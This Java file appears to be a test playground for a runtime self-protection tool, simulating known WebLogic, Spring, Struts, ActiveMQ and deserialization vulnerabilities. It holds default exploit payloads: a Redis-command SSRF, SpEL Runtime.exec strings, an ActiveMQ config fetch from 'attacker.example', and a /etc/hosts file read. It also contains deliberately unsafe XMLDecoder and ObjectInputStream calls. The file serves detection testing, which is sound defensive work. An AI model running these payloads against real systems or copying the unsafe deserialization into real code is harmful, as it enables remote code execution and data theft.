package io.ohmyrasp.playground;

import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.Part;
import java.beans.XMLDecoder;
import java.io.ByteArrayInputStream;
import java.io.IOException;
import java.io.ObjectInputStream;
import java.lang.management.ManagementFactory;
import java.net.URI;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import javax.management.MBeanServer;
import javax.management.ObjectName;
import javax.xml.XMLConstants;
import javax.xml.parsers.DocumentBuilderFactory;
import org.w3c.dom.Element;
import org.w3c.dom.Node;
import org.w3c.dom.NodeList;
import org.xml.sax.InputSource;

final class PlaygroundFrameworkEndpoints {
  private PlaygroundFrameworkEndpoints() {}

  static boolean weblogicWeakPasswordFileReadRequest(HttpServletRequest request) {
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/hello/file.jsp");
  }

  static String weblogicWeakPasswordFileRead(HttpServletRequest request)
      throws IOException {
    return PlaygroundCoreSinks.readFile(request);
  }

  static String weblogicUddiExplorerSsrf(HttpServletRequest request) throws Exception {
    String target =
        PlaygroundSupport.value(
            request,
            "operator",
            "http://172.19.0.2:6379/test%0D%0A%0D%0Aconfig%20set%20dir%20/etc/%0D%0Asave");
    URL url = URI.create(target).toURL();
    PlaygroundSupport.hook("beforeUrlOpen", new Class<?>[] {Object.class}, url);
    return "weblogic-uddi-operator=" + url.getHost();
  }

  static String weblogicWsUtcKeystoreUpload(HttpServletRequest request) throws Exception {
    String filename = PlaygroundSupport.value(request, "filename", "shell.jsp");
    PlaygroundSupport.hook("beforeFileUpload", new Class<?>[] {String.class}, filename);
    return "weblogic-ws-utc-keystore=" + filename;
  }

  static String weblogicWorkContextXmlDecoder(HttpServletRequest request) throws Exception {
    String body = new String(request.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
    String payload = extractWorkContextXmlDecoder(body);
    if (payload.isBlank()) {
      payload = PlaygroundPayloads.xmlDecoderProcessPayload();
    }
    try (XMLDecoder decoder =
        new XMLDecoder(new ByteArrayInputStream(payload.getBytes(StandardCharsets.UTF_8)))) {
      Object value = decoder.readObject();
      return "weblogic-workcontext=" + PlaygroundSupport.firstLine(String.valueOf(value));
    }
  }

  private static String extractWorkContextXmlDecoder(String xml) {
    if (xml == null || xml.isBlank()) {
      return "";
    }
    try {
      DocumentBuilderFactory factory = DocumentBuilderFactory.newInstance();
      factory.setNamespaceAware(true);
      factory.setXIncludeAware(false);
      factory.setExpandEntityReferences(false);
      factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
      factory.setFeature("http://xml.org/sax/features/external-general-entities", false);
      factory.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
      factory.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "");
      factory.setAttribute(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "");
      Element root =
          factory
              .newDocumentBuilder()
              .parse(new InputSource(new ByteArrayInputStream(xml.getBytes(StandardCharsets.UTF_8))))
              .getDocumentElement();
      NodeList contexts = root.getElementsByTagNameNS("*", "WorkContext");
      for (int i = 0; i < contexts.getLength(); i++) {
        Node item = contexts.item(i);
        if (item instanceof Element context) {
          Element decoder = findXmlDecoderElement(context);
          if (decoder != null) {
            return PlaygroundSupport.serializeXml(decoder);
          }
        }
      }
    } catch (Exception ignored) {
      return "";
    }
    return "";
  }

  private static Element findXmlDecoderElement(Element element) {
    Element fallback = null;
    NodeList children = element.getChildNodes();
    for (int i = 0; i < children.getLength(); i++) {
      Node child = children.item(i);
      if (child instanceof Element childElement) {
        if (PlaygroundSupport.elementNamed(childElement, "java")) {
          if ("java.beans.XMLDecoder".equals(childElement.getAttribute("class"))) {
            return childElement;
          }
          if (fallback == null) {
            fallback = childElement;
          }
        }
        Element nested = findXmlDecoderElement(childElement);
        if (nested != null) {
          return nested;
        }
      }
    }
    return fallback;
  }

  static boolean springCloudGatewayRouteRequest(HttpServletRequest request) {
    String path = request.getRequestURI();
    String context = request.getContextPath();
    if (context != null && !context.isBlank() && path.startsWith(context)) {
      path = path.substring(context.length());
    }
    return path.startsWith("/actuator/gateway/routes/");
  }

  static String springCloudGatewayRouteConfig(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body =
          "{\"filters\":[{\"name\":\"AddResponseHeader\",\"args\":{\"value\":\"#{T(java.lang.Runtime).getRuntime().exec('id')}\"}}],\"uri\":\"http://example.com\"}";
    }
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        request.getRequestURI(),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "spring-cloud-gateway-route=" + body.length();
  }

  static boolean springMessagingSockJsRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    String path = PlaygroundSupport.requestPathWithoutContext(request);
    return path.startsWith("/gs-guide-websocket/") && path.endsWith("/xhr_send");
  }

  static String springMessagingSockJs(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        PlaygroundSupport.requestPathWithoutContext(request),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "spring-messaging-stomp-selector=" + body.length();
  }

  static boolean springDataRestJsonPatchRequest(HttpServletRequest request) {
    if (!"PATCH".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    String path = request.getRequestURI();
    String context = request.getContextPath();
    if (context != null && !context.isBlank() && path.startsWith(context)) {
      path = path.substring(context.length());
    }
    return path.startsWith("/customers/");
  }

  static String springDataRestJsonPatch(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body =
          "[{\"op\":\"replace\",\"path\":\"T(java.lang.Runtime).getRuntime().exec(new java.lang.String(new byte[]{116,111,117,99,104,32,47,116,109,112,47,115,117,99,99,101,115,115}))/lastname\",\"value\":\"vulhub\"}]";
    }
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        request.getRequestURI(),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json-patch+json"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "spring-data-rest-json-patch=" + body.length();
  }

  static String strutsAction(HttpServletRequest request) throws Exception {
    String servletPath = PlaygroundSupport.valueOrDefault(request.getServletPath(), "/index.action");
    String contentType = PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "");
    String normalizedContentType = contentType.toLowerCase(Locale.ROOT);
    if (!normalizedContentType.startsWith("multipart/form-data")
        || !normalizedContentType.contains("boundary=")) {
      return "struts-action=" + servletPath;
    }
    List<Part> parts = List.copyOf(request.getParts());
    for (Part part : parts) {
      if (strutsFilenameBindingField(part.getName())) {
        String filename = new String(part.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
        PlaygroundSupport.hook(
            "beforeSyntheticHttpRequest",
            new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class},
            request.getMethod(),
            PlaygroundSupport.requestPathWithoutContext(request),
            part.getName() + "=[redacted]",
            Map.of(part.getName(), List.of(filename)),
            Map.of(
                "content-type",
                contentType,
                "user-agent",
                PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")));
      }
    }
    int submittedFiles = 0;
    for (Part part : parts) {
      if (part.getSubmittedFileName() != null) {
        submittedFiles++;
      }
    }
    return "struts-action=" + servletPath + " uploaded=" + submittedFiles;
  }

  private static boolean strutsFilenameBindingField(String name) {
    if (name == null || name.isBlank()) {
      return false;
    }
    String normalized = name.toLowerCase(Locale.ROOT).replace("_", "").replace("-", "");
    return normalized.equals("filename") || normalized.endsWith("filename");
  }

  static boolean strutsXmlRestRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    String contentType = PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "").toLowerCase(Locale.ROOT);
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/orders/3/edit")
        && contentType.contains("xml");
  }

  static String strutsXmlRest(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body = PlaygroundPayloads.strutsXmlPolymorphicGadgetBody();
    }
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        PlaygroundSupport.requestPathWithoutContext(request),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/xml"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "struts-xml-rest=" + body.length();
  }

  static String activemqFileserver(HttpServletRequest request) throws Exception {
    String source =
        request.getServletPath() + (request.getPathInfo() == null ? "" : request.getPathInfo());
    String method = request.getMethod();
    if ("MOVE".equalsIgnoreCase(method) || "COPY".equalsIgnoreCase(method)) {
      String destination = request.getHeader("Destination");
      PlaygroundSupport.hook(
          "beforeWebdavUpload",
          new Class<?>[] {String.class, String.class, String.class},
          source,
          destination == null ? "" : destination,
          method);
      return "activemq-fileserver-move=" + source + " -> " + destination;
    }
    if ("PUT".equalsIgnoreCase(method)) {
      request.getInputStream().readAllBytes();
      return "activemq-fileserver-put=" + source;
    }
    return "activemq-fileserver=" + source;
  }

  static String activemqJolokiaMBeanInvoke(HttpServletRequest request) throws Exception {
    String body = new String(request.getInputStream().readNBytes(8192), StandardCharsets.UTF_8);
    String mbean =
        PlaygroundSupport.jsonStringField(body, "mbean", "org.apache.activemq:type=Broker,brokerName=localhost");
    String operation =
        PlaygroundSupport.jolokiaOperationName(PlaygroundSupport.jsonStringField(body, "operation", "addNetworkConnector"));
    List<String> arguments = PlaygroundSupport.jsonStringArrayValues(body, "arguments");
    if (arguments.isEmpty()) {
      arguments = List.of("static:(vm://evil?brokerConfig=xbean:http://attacker.example/poc.xml)");
    }
    MBeanServer server = ManagementFactory.getPlatformMBeanServer();
    ObjectName name = new ObjectName(mbean);
    if (!server.isRegistered(name)) {
      server.registerMBean(new PlaygroundBroker(), name);
    }
    Object result =
        server.invoke(
            name, operation, arguments.toArray(), PlaygroundSupport.jmxStringSignatures(arguments.size()));
    return "activemq-jolokia=" + PlaygroundSupport.firstLine(String.valueOf(result));
  }

  static boolean activeMqObjectMessageBrowseRequest(HttpServletRequest request) {
    if (!"GET".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/admin/message.jsp");
  }

  static String activeMqObjectMessageBrowse(HttpServletRequest request) throws Exception {
    PlaygroundSupport.hook(
        "beforeSyntheticDeserializationClass",
        new Class<?>[] {String.class, List.class},
        "com.rometools.rome.feed.impl.ToStringBean",
        List.of(
            "org.apache.activemq.command.ActiveMQObjectMessage",
            "org.apache.activemq.util.ClassLoadingAwareObjectInputStream",
            "java.io.ObjectInputStream",
            "org.apache.activemq.web.MessageServletSupport"));
    return "activemq-object-message-browse="
        + PlaygroundSupport.value(request, "JMSDestination", "event")
        + ":"
        + PlaygroundSupport.value(request, "JMSMessageID", "ID:1");
  }

  static boolean tomcatSessionDeserializeRequest(HttpServletRequest request) {
    if (!"GET".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    if (!PlaygroundSupport.requestPathWithoutContext(request).equals("/")) {
      return false;
    }
    String sessionId = PlaygroundSupport.cookieValue(request, "JSESSIONID");
    return !sessionId.isBlank() && sessionId.startsWith(".");
  }

  static String tomcatSessionDeserialize(HttpServletRequest request) throws Exception {
    String sessionId = PlaygroundSupport.cookieValue(request, "JSESSIONID");
    PlaygroundSupport.hook(
        "beforeSessionDeserialization",
        new Class<?>[] {String.class, String.class},
        PlaygroundSupport.valueOrDefault(sessionId, ".deserialize"),
        "TomcatFileStore");
    return "tomcat-session-deserialize=" + PlaygroundSupport.valueOrDefault(sessionId, ".deserialize");
  }

  static boolean tomcatDefaultServletPutRequest(HttpServletRequest request) {
    if (!"PUT".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    String path = PlaygroundSupport.requestPathWithoutContext(request).toLowerCase(Locale.ROOT);
    return path.equals("/deserialize/session")
        || path.endsWith(".jsp")
        || path.contains(".jsp/")
        || path.contains(".jsp;");
  }

  static String jbossHttpObjectStream(HttpServletRequest request, String component)
      throws Exception {
    var input = request.getInputStream();
    byte[] body = input.readAllBytes();
    return "jboss-http-object-stream=" + component + " bytes=" + body.length;
  }

  static String casLogin(HttpServletRequest request) throws Exception {
    String execution = PlaygroundSupport.value(request, "execution", "");
    if (!execution.isBlank()) {
      PlaygroundSupport.hook(
          "beforeSyntheticDeserializationClass",
          new Class<?>[] {String.class, List.class},
          "org.apache.commons.collections4.functors.InvokerTransformer",
          PlaygroundPayloads.casWebflowStateStack());
    }
    return "cas-login=" + PlaygroundSupport.value(request, "username", "");
  }

  static String cxfAegisXopAttachment(HttpServletRequest request) throws Exception {
    String body = new String(request.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
    String href = extractXopIncludeHref(body);
    if (href.isBlank()) {
      href = "file:///etc/hosts";
    }
    PlaygroundSupport.hook(
        "beforeXmlAttachmentReference",
        new Class<?>[] {String.class, String.class},
        "cxf-aegis-xop",
        href);
    return "cxf-aegis-xop=" + href;
  }

  private static String extractXopIncludeHref(String body) {
    if (body == null || body.isBlank()) {
      return "";
    }
    Matcher matcher =
        Pattern.compile("(?is)<(?:xop:)?Include\\b[^>]*\\bhref\\s*=\\s*([\"'])(.*?)\\1")
            .matcher(body);
    return matcher.find() ? matcher.group(2).trim() : "";
  }

  static String coldfusionAmfDeserialize(HttpServletRequest request) throws Exception {
    byte[] body = request.getInputStream().readAllBytes();
    int offset = PlaygroundSupport.javaSerializationStreamOffset(body);
    ByteArrayInputStream inputBytes =
        offset >= 0
            ? new ByteArrayInputStream(body, offset, body.length - offset)
            : new ByteArrayInputStream(PlaygroundSupport.serializedEvilBytes());
    try (ObjectInputStream input = new ObjectInputStream(inputBytes)) {
      Object value = input.readObject();
      return "coldfusion-amf=" + value.getClass().getName();
    }
  }

  static String coldfusionWddxAccessManager(HttpServletRequest request) {
    return "coldfusion-wddx=" + PlaygroundSupport.value(request, "argumentCollection", "").length();
  }

  static String fastjsonParse(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    List<String> types = PlaygroundSupport.jsonStringFieldValues(body, "@type");
    for (String type : types) {
      PlaygroundSupport.hook("beforePolymorphicType", new Class<?>[] {String.class, String.class}, "fastjson", type);
    }
    return "fastjson-types=" + types.size();
  }

  static String jacksonExploit(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    List<String> paramStrings = PlaygroundSupport.jsonStringArrayValues(body, "param");
    String type =
        paramStrings.isEmpty()
            ? PlaygroundSupport.value(
                request,
                "type",
                "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl")
            : paramStrings.get(0);
    PlaygroundSupport.hook("beforePolymorphicType", new Class<?>[] {String.class, String.class}, "jackson", type);
    return "jackson-type=" + type;
  }

  static boolean dubboHttpInvokerRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/org.vulhub.api.CalcService");
  }

  static String dubboHttpInvoker(HttpServletRequest request) throws Exception {
    return "dubbo-http-invoker=" + Math.max(request.getContentLengthLong(), 0);
  }
}
